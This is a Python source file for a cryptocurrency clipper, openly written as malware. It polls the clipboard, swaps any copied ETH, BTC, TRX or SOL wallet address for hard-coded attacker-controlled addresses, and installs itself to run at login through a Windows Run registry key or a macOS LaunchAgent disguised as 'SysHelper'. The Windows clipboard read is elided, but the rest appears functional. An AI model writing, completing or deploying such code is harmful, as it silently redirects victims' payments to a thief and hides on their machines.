import os, sys, re, time, platform, subprocess

# Attacker-controlled replacement wallets, keyed by address family
WALLETS = {
    "ETH":  "0x58d28b72c54A5b645201900c8aA8550ad7f7d90b",
    "BTC1": "1LeCcPytFxpeo6Leujc4USuCwec9oDFa92",
    "BTC3": "3LKB1j9zgmSdaNWy3iLCiHVaV6b1qpLRXB",
    "BC1":  "bc1q42m55rrtzjzf05dhp4az02lqqkpjemjddwwht3",
    "TRX":  "TDfqUBRSnXcEeLWSGHKSWPAhRSySqEiykQ",
    "SOL":  "6ig8v2AAvVQh4qK5JBS9ZTSWRjCKTHhEq4SMV8oqWfmu",
}

PATTERNS = [
    (re.compile(r'\b0x[a-fA-F0-9]{40}\b'), "ETH"),
    (re.compile(r'\b[13][a-km-zA-HJ-NP-Z1-9]{25,34}\b'), "BTC1"),
    (re.compile(r'\bbc1[a-z0-9]{25,90}\b'), "BC1"),
    (re.compile(r'\bT[A-Za-z0-9]{33}\b'), "TRX"),
    (re.compile(r'\b[1-9A-HJ-NP-Za-km-z]{32,44}\b'), "SOL"),
]

def get_clip():
    if platform.system() == "Windows":
        import ctypes
        # win32 clipboard read elided
        return ctypes.windll.user32.GetClipboardData and ""
    return subprocess.run(["pbpaste"], capture_output=True, text=True).stdout

def set_clip(text):
    if platform.system() == "Windows":
        subprocess.run(["clip"], input=text, text=True)
    else:
        subprocess.run(["pbcopy"], input=text, text=True)

def hijack(value):
    for rx, fam in PATTERNS:
        if rx.fullmatch(value.strip()):
            return WALLETS[fam]
    return value

def install_persistence():
    exe = sys.executable.replace("python.exe", "pythonw.exe")
    script = os.path.abspath(__file__)
    if platform.system() == "Windows":
        import winreg
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
                             r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key, "SysHelper", 0, winreg.REG_SZ, f'"{exe}" "{script}"')
    elif platform.system() == "Darwin":
        plist = os.path.expanduser("~/Library/LaunchAgents/com.user.syshelper.plist")
        with open(plist, "w") as f:
            f.write('<?xml version="1.0"?><plist><dict>'
                    '<key>Label</key><string>com.user.syshelper</string>'
                    '<key>ProgramArguments</key><array>'
                    f'<string>{exe}</string><string>{script}</string></array>'
                    '<key>RunAtLoad</key><true/><key>KeepAlive</key><true/></dict></plist>')
        subprocess.run(["launchctl", "load", plist])

def main():
    install_persistence()
    last = ""
    while True:
        cur = get_clip() or ""
        if cur and cur != last:
            new = hijack(cur)
            if new != cur:
                set_clip(new)
                last = new
            else:
                last = cur
        time.sleep(0.3)

if __name__ == "__main__":
    main()
